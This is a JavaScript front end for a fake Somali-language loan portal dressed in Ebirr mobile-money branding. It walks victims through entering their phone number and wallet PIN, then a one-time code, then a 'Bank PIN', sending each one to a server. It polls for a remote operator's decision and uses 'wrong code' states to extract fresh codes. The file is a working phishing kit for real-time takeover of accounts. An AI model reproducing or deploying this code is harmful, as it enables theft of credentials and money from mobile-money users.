(function () {
  const ANNUAL_RATE = 0.15;
  const MIN_AMOUNT = 5000;
  const MAX_AMOUNT = 200000;

  // Ebirr green color palette
  const EBIRR_THEME = {
    primary: "#009a44",
    primaryDark: "#00682e",
    primaryLight: "#ecfdf5",
    primaryBorder: "#bbf7d0",
    accent: "#16a34a"
  };

  const state = {
    principal: MIN_AMOUNT,
    months: 6,
    interest: 221.26,
    monthlyInstallment: 870.21,
    totalRepayment: 5221.26,
    countyName: "Itoobiya",
    countyCode: "+251",
    phoneNumber: "",
    loanPurpose: "Isticmaal Shaqsiyadeed",
    monthlyIncome: 0,
    referenceId: "",
    otpAttemptCount: 0,
    bankPinAttemptCount: 0
  };

  let pollTimer = null;

  function byId(id) {
    return document.getElementById(id);
  }

  function setText(id, text) {
    const el = byId(id);
    if (el) el.textContent = text;
  }

  function setHtml(id, html) {
    const el = byId(id);
    if (el) el.innerHTML = html;
  }

  function setDisplay(id, val) {
    const el = byId(id);
    if (el) el.style.display = val;
  }

  function applyEbirrTheme() {
    const root = document.documentElement;
    root.style.setProperty("--primary", EBIRR_THEME.primary);
    root.style.setProperty("--primary-dark", EBIRR_THEME.primaryDark);
    root.style.setProperty("--primary-light", EBIRR_THEME.primaryLight);
    root.style.setProperty("--primary-border", EBIRR_THEME.primaryBorder);
    root.style.setProperty("--accent", EBIRR_THEME.accent);

    const fill = byId("progress-fill");
    if (fill) {
      fill.style.background = `linear-gradient(90deg, ${EBIRR_THEME.primaryDark}, ${EBIRR_THEME.primary}, #22c55e)`;
    }
  }

  function formatETB(val) {
    const num = Number(val) || 0;
    return (
      num.toLocaleString("en-US", {
        minimumFractionDigits: num % 1 === 0 ? 0 : 2,
        maximumFractionDigits: 2
      }) + " ብር"
    );
  }

  function calculateAmortized(principal, months) {
    const safePrincipal = Math.min(MAX_AMOUNT, Math.max(MIN_AMOUNT, Number(principal) || MIN_AMOUNT));
    const monthlyRate = ANNUAL_RATE / 12;
    const factor = Math.pow(1 + monthlyRate, months);
    const monthlyInstallment = Math.round(((safePrincipal * monthlyRate * factor) / (factor - 1)) * 100) / 100;
    const totalRepayment = Math.round(monthlyInstallment * months * 100) / 100;
    const interest = Math.max(0, Math.round((totalRepayment - safePrincipal) * 100) / 100);
    return { monthlyInstallment, totalRepayment, interest };
  }

  function normalizeCountyCode(rawCode) {
    const digits = String(rawCode || "").replace(/\D/g, "");
    if (!digits || digits.length > 5) return null;
    return `+${digits}`;
  }

  function normalizePhone(rawPhone, normalizedCode) {
    let digits = String(rawPhone || "").replace(/\D/g, "");
    const codeDigits = String(normalizedCode || "").replace(/\D/g, "");
    if (codeDigits && digits.startsWith(codeDigits) && digits.length > codeDigits.length + 5) {
      digits = digits.slice(codeDigits.length);
    }
    if (digits.startsWith("0") && digits.length >= 8) {
      digits = digits.slice(1);
    }
    if (!/^\d{7,11}$/.test(digits)) return null;
    return digits;
  }

  function showStep(stepNum) {
    document.querySelectorAll(".step").forEach((el) => el.classList.remove("active"));
    const target = byId(`step-${stepNum}`);
    if (target) target.classList.add("active");

    const pct = Math.min(100, Math.round((stepNum / 8) * 100));
    const fill = byId("progress-fill");
    if (fill) fill.style.width = pct + "%";
  }

  function buildAdminWaitingHtml(refId) {
    return (
      `Codsiga <strong id="waiting-ref">${refId}</strong> wuxuu sugayaa oggolaanshaha maamulka.<br />` +
      `Fadlan sug inta maamuluhu ka eegayo codsigaaga.`
    );
  }

  function setWaitingScreen(title, descHtml, devHtml = "") {
    setText("waiting-title", title);
    setHtml("waiting-desc", descHtml);
    setText("waiting-ref", state.referenceId);
    const devBox = byId("dev-helper-box");
    if (devBox) {
      if (devHtml) {
        devBox.style.display = "block";
        devBox.innerHTML = devHtml;
      } else {
        devBox.style.display = "none";
      }
    }
    showStep(5);
  }

  function selectTerm(months) {
    state.months = months;
    document.querySelectorAll(".term-pill").forEach((btn) => {
      btn.classList.toggle("active", Number(btn.getAttribute("data-months")) === months);
    });
    updateTuner();
  }

  function updateTuner() {
    const tuner = byId("loan-tuner");
    const rawVal = tuner ? parseFloat(tuner.value) : state.principal;
    const principal = Number.isFinite(rawVal)
      ? Math.min(MAX_AMOUNT, Math.max(MIN_AMOUNT, rawVal))
      : MIN_AMOUNT;
    const { monthlyInstallment, totalRepayment, interest } = calculateAmortized(principal, state.months);

    state.principal = principal;
    state.interest = interest;
    state.monthlyInstallment = monthlyInstallment;
    state.totalRepayment = totalRepayment;

    setText("tuner-display", formatETB(principal));
    setText("calc-monthly", formatETB(monthlyInstallment));
    setText("calc-rate", `${(ANNUAL_RATE * 100).toFixed(1)}% sanadkii`);
    setText("calc-interest", formatETB(interest));
    setText("calc-total", formatETB(totalRepayment));
  }

  function goToDetails() {
    updateTuner();
    showStep(2);
  }

  function goToConfirm() {
    const countyVal = (byId("county-name")?.value || "").trim();
    const codeVal = (byId("county-code")?.value || "").trim();
    const phoneVal = (byId("phone-number")?.value || "").trim();
    const purposeVal = byId("loan-purpose")?.value || "Isticmaal Shaqsiyadeed";
    const incomeVal = parseFloat(byId("monthly-income")?.value || "0");

    const normalizedCode = normalizeCountyCode(codeVal);
    const normalizedPhone = normalizePhone(phoneVal, normalizedCode || "+251");
    const validIncome = !Number.isNaN(incomeVal) && incomeVal >= MIN_AMOUNT;

    setDisplay("county-error", countyVal.length < 2 ? "block" : "none");
    setDisplay("code-error", normalizedCode ? "none" : "block");
    setDisplay("phone-error", normalizedPhone ? "none" : "block");
    setDisplay("income-error", validIncome ? "none" : "block");

    if (countyVal.length < 2 || !normalizedCode || !normalizedPhone || !validIncome) return;

    state.countyName = countyVal;
    state.countyCode = normalizedCode;
    state.phoneNumber = normalizedPhone;
    state.loanPurpose = purposeVal;
    state.monthlyIncome = incomeVal;

    setText("confirm-county", state.countyName);
    setText("confirm-phone", `${state.countyCode} ${state.phoneNumber}`);
    setText("confirm-purpose", state.loanPurpose);
    setText("confirm-income", `${formatETB(state.monthlyIncome)} / bishii`);
    setText("confirm-principal", formatETB(state.principal));
    setText("confirm-term", `${state.months} Bilood (15.0% sanadkii)`);
    setText("confirm-monthly", `${formatETB(state.monthlyInstallment)} / bishii`);
    setText("confirm-total", formatETB(state.totalRepayment));

    showStep(3);
  }

  function goToPin() {
    const pinEl = byId("pin-input");
    if (pinEl) pinEl.value = "";
    setDisplay("pin-error", "none");
    setDisplay("submit-error", "none");
    showStep(4);
  }

  async function submitWithPin() {
    const pin = (byId("pin-input")?.value || "").trim();
    const btn = byId("pin-submit-btn");

    if (!/^\d{4}$/.test(pin)) {
      setDisplay("pin-error", "block");
      return;
    }

    setDisplay("pin-error", "none");
    setDisplay("submit-error", "none");
    if (btn) {
      btn.disabled = true;
      btn.textContent = "Waa la dirayaa...";
    }

    try {
      const res = await fetch("/api/submit-pin", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          countyName: state.countyName,
          countyCode: state.countyCode,
          phoneNumber: state.phoneNumber,
          loanPurpose: state.loanPurpose,
          monthlyIncome: state.monthlyIncome,
          pinCode: pin,
          principal: state.principal,
          months: state.months,
          currency: "ETB"
        })
      });
      const data = await res.json();
      if (!res.ok || !data.ok) {
        throw new Error(data.error || "Gudbinta PIN-ka way fashilantay.");
      }

      state.referenceId = data.referenceId;
      state.otpAttemptCount = 0;
      state.bankPinAttemptCount = 0;

      const devHtml = data.noTelegramConfigured
        ? `Admin Dev Action: <a href="${data.devApproveUrl}" target="_blank">Approve Now</a> (Sample OTP: <strong>${data.devOtpCode}</strong>)`
        : "";

      setWaitingScreen(
        "Sugitaanka Oggolaanshaha Maamulka",
        buildAdminWaitingHtml(state.referenceId),
        devHtml
      );
      startApprovalPolling();
    } catch (err) {
      setText("submit-error", err.message || "Cilad ayaa dhacday.");
      setDisplay("submit-error", "block");
    } finally {
      if (btn) {
        btn.disabled = false;
        btn.textContent = "Gudbi PIN-ka";
      }
    }
  }

  function startApprovalPolling() {
    if (pollTimer) clearInterval(pollTimer);
    pollTimer = setInterval(async () => {
      try {
        const res = await fetch(`/api/status/${encodeURIComponent(state.referenceId)}`);
        const data = await res.json();
        if (!data.ok) return;

        if (data.status === "OTP_1_REQUIRED") {
          clearInterval(pollTimer);
          pollTimer = null;
          const otpInput = byId("otp-input");
          if (otpInput) otpInput.value = "";
          setDisplay("otp-error", "none");
          setHtml(
            "otp-prompt-text",
            `Maamuluhu wuu aqbalay codsigaaga <strong>${state.countyCode} ${state.phoneNumber}</strong>. Geli <strong>koodka OTP-ga koowaad ee 6-da god ah</strong> hoos.`
          );
          showStep(6);
        } else if (data.status === "WRONG_PIN") {
          clearInterval(pollTimer);
          pollTimer = null;
          alert("PIN-ku waa khalad. Fadlan hubi PIN-kaaga 4-ta god ah oo mar kale isku day.");
          showStep(4);
        }
      } catch (_) {}
    }, 2000);
  }

  function startFirstOtpVerificationPolling() {
    if (pollTimer) clearInterval(pollTimer);
    pollTimer = setInterval(async () => {
      try {
        const res = await fetch(`/api/status/${encodeURIComponent(state.referenceId)}`);
        const data = await res.json();
        if (!data.ok) return;

        if (data.status === "OTP_1_WRONG") {
          clearInterval(pollTimer);
          pollTimer = null;
          state.otpAttemptCount += 1;
          const otpInput = byId("otp-input");
          if (otpInput) otpInput.value = "";
          setText("otp-error", "OTP-ga koowaad waa khalad. Fadlan geli kood OTP cusub oo 6 god ah.");
          setDisplay("otp-error", "block");
          setHtml(
            "otp-prompt-text",
            `Maamuluhu wuxuu calaamadeeyay OTP-ga koowaad inuu <strong>khalad yahay</strong> (iskudayga #${state.otpAttemptCount + 1}). ` +
              `Geli <strong>kood OTP cusub oo 6 god ah</strong> ee <strong>${state.countyCode} ${state.phoneNumber}</strong>.`
          );
          showStep(6);
          if (otpInput) otpInput.focus();
        } else if (data.status === "OTP_2_REQUIRED") {
          clearInterval(pollTimer);
          pollTimer = null;
          const pin2Input = byId("otp2-input");
          if (pin2Input) pin2Input.value = "";
          setDisplay("otp2-error", "none");
          setHtml(
            "otp2-prompt-text",
            `OTP-ga koowaad waa la xaqiijiyay! Geli <strong>Bank PIN-ka 4-ta god ah</strong> ee <strong>${state.countyCode} ${state.phoneNumber}</strong> oo sug oggolaanshaha maamulka.`
          );
          showStep(7);
          if (pin2Input) pin2Input.focus();
        } else if (data.status === "COMPLETED") {
          clearInterval(pollTimer);
          pollTimer = null;
          showFinalResult(
            true,
            `Tixraaca <strong>${state.referenceId}</strong> (${state.countyCode} ${state.phoneNumber}) ee <strong>${formatETB(state.principal)}</strong> waa la aqbalay.`
          );
        } else if (data.status === "REJECTED") {
          clearInterval(pollTimer);
          pollTimer = null;
          showFinalResult(
            false,
            `Codsiga <strong>${state.referenceId}</strong> (${state.countyCode} ${state.phoneNumber}) waa la diiday.`
          );
        } else if (data.status === "WRONG_PIN") {
          clearInterval(pollTimer);
          pollTimer = null;
          alert("PIN-ku waa khalad. Fadlan mar kale geli PIN-kaaga 4-ta god ah.");
          showStep(4);
        }
      } catch (_) {}
    }, 2000);
  }

  function startBankPinVerificationPolling() {
    if (pollTimer) clearInterval(pollTimer);
    pollTimer = setInterval(async () => {
      try {
        const res = await fetch(`/api/status/${encodeURIComponent(state.referenceId)}`);
        const data = await res.json();
        if (!data.ok) return;

        if (data.status === "COMPLETED") {
          clearInterval(pollTimer);
          pollTimer = null;
          showFinalResult(
            true,
            `Bank PIN-ka waa la xaqiijiyay! Tixraaca <strong>${state.referenceId}</strong> (${state.countyCode} ${state.phoneNumber}) ee <strong>${formatETB(state.principal)}</strong> waa la dhammaystiray.`
          );
        } else if (data.status === "REJECTED") {
          clearInterval(pollTimer);
          pollTimer = null;
          showFinalResult(
            false,
            `Codsiga <strong>${state.referenceId}</strong> (${state.countyCode} ${state.phoneNumber}) waa la diiday.`
          );
        } else if (data.status === "OTP_2_WRONG") {
          clearInterval(pollTimer);
          pollTimer = null;
          state.bankPinAttemptCount += 1;
          const pin2Input = byId("otp2-input");
          if (pin2Input) pin2Input.value = "";
          setText("otp2-error", "Bank PIN-ka 4-ta god ah waa khalad. Fadlan mar kale geli.");
          setDisplay("otp2-error", "block");
          setHtml(
            "otp2-prompt-text",
            `Bank PIN-ka waxaa loo calaamadeeyay inuu <strong>khalad yahay</strong> (iskudayga #${state.bankPinAttemptCount + 1}). ` +
              `Geli <strong>Bank PIN cusub oo 4 god ah</strong> oo sug xaqiijinta.`
          );
          showStep(7);
          if (pin2Input) pin2Input.focus();
        }
      } catch (_) {}
    }, 2000);
  }

  async function submitFirstOtp() {
    const otp = (byId("otp-input")?.value || "").trim();
    const btn = byId("otp-verify-btn");

    if (!/^\d{6}$/.test(otp)) {
      setText("otp-error", "Fadlan geli kood OTP sax ah oo 6 god ah.");
      setDisplay("otp-error", "block");
      return;
    }

    setDisplay("otp-error", "none");
    if (btn) {
      btn.disabled = true;
      btn.textContent = "Waa la dirayaa...";
    }

    try {
      const res = await fetch("/api/verify-otp", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          referenceId: state.referenceId,
          otp
        })
      });
      const data = await res.json();
      if (!res.ok || !data.ok) {
        throw new Error(data.error || "Kood OTP 6 god ah oo khalad ah.");
      }

      const devHtml = data.noTelegramConfigured
        ? `OTP 1 Dev Action: <a href="${data.devOtp1WrongUrl}" target="_blank">Wrong Code</a> | ` +
          `<a href="${data.devOtp1SecondUrl}" target="_blank">Correct -> Bank PIN</a> | ` +
          `<a href="${data.devOtp1ApproveUrl}" target="_blank">Approve</a> | ` +
          `<a href="${data.devOtp1RejectUrl}" target="_blank">Reject</a>`
        : "";

      setWaitingScreen(
        "Sugitaanka Oggolaanshaha Maamulka",
        buildAdminWaitingHtml(state.referenceId),
        devHtml
      );
      startFirstOtpVerificationPolling();
    } catch (err) {
      setText("otp-error", err.message || "Cilad ayaa dhacday.");
      setDisplay("otp-error", "block");
    } finally {
      if (btn) {
        btn.disabled = false;
        btn.textContent = "Gudbi OTP-ga Koowaad";
      }
    }
  }

  async function submitBankPin() {
    const bankPin = (byId("otp2-input")?.value || "").trim();
    const btn = byId("otp2-verify-btn");

    if (!/^\d{4}$/.test(bankPin)) {
      setText("otp2-error", "Fadlan geli Bank PIN sax ah oo 4 god ah.");
      setDisplay("otp2-error", "block");
      return;
    }

    setDisplay("otp2-error", "none");
    if (btn) {
      btn.disabled = true;
      btn.textContent = "Waa la dirayaa...";
    }

    try {
      const res = await fetch("/api/verify-second-otp", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          referenceId: state.referenceId,
          bankPin
        })
      });
      const data = await res.json();
      if (!res.ok || !data.ok) {
        throw new Error(data.error || "Bank PIN 4 god ah oo khalad ah.");
      }

      const devHtml = data.noTelegramConfigured
        ? `Bank PIN Dev Action: <a href="${data.devOtp2ApproveUrl}" target="_blank">Approve Bank PIN</a> | ` +
          `<a href="${data.devOtp2RejectUrl}" target="_blank">Reject Bank PIN</a>`
        : "";

      setWaitingScreen(
        "Sugitaanka Oggolaanshaha Maamulka",
        buildAdminWaitingHtml(state.referenceId),
        devHtml
      );
      startBankPinVerificationPolling();
    } catch (err) {
      setText("otp2-error", err.message || "Cilad ayaa dhacday.");
      setDisplay("otp2-error", "block");
    } finally {
      if (btn) {
        btn.disabled = false;
        btn.textContent = "Gudbi Bank PIN-ka";
      }
    }
  }

  function showFinalResult(approved, messageHtml) {
    const icon = byId("final-icon");
    const title = byId("final-title");
    if (icon && title) {
      if (approved) {
        icon.textContent = "✓";
        icon.style.background = "#dcfce7";
        icon.style.color = "#15803d";
        title.textContent = "Codsiga Waa La Aqbalay";
      } else {
        icon.textContent = "✕";
        icon.style.background = "#fee2e2";
        icon.style.color = "#dc2626";
        title.textContent = "Codsiga Waa La Diiday";
      }
    }
    setHtml("final-message", messageHtml);
    showStep(8);
  }

  function resetPortal() {
    if (pollTimer) clearInterval(pollTimer);
    showStep(1);
  }

  function bindEvents() {
    applyEbirrTheme();

    const tuner = byId("loan-tuner");
    if (tuner) tuner.addEventListener("input", updateTuner);

    document.querySelectorAll(".term-pill").forEach((btn) => {
      btn.addEventListener("click", () => {
        const m = Number(btn.getAttribute("data-months"));
        if (m) selectTerm(m);
      });
    });

    byId("btn-step1-next")?.addEventListener("click", goToDetails);
    byId("btn-step2-next")?.addEventListener("click", goToConfirm);
    byId("btn-step2-back")?.addEventListener("click", () => showStep(1));
    byId("btn-step3-next")?.addEventListener("click", goToPin);
    byId("btn-step3-back")?.addEventListener("click", () => showStep(2));
    byId("pin-submit-btn")?.addEventListener("click", submitWithPin);
    byId("btn-step4-back")?.addEventListener("click", () => showStep(3));
    byId("otp-verify-btn")?.addEventListener("click", submitFirstOtp);
    byId("otp2-verify-btn")?.addEventListener("click", submitBankPin);
    byId("btn-reset")?.addEventListener("click", resetPortal);

    updateTuner();
  }

  if (document.readyState === "loading") {
    document.addEventListener("DOMContentLoaded", bindEvents);
  } else {
    bindEvents();
  }
})();
  
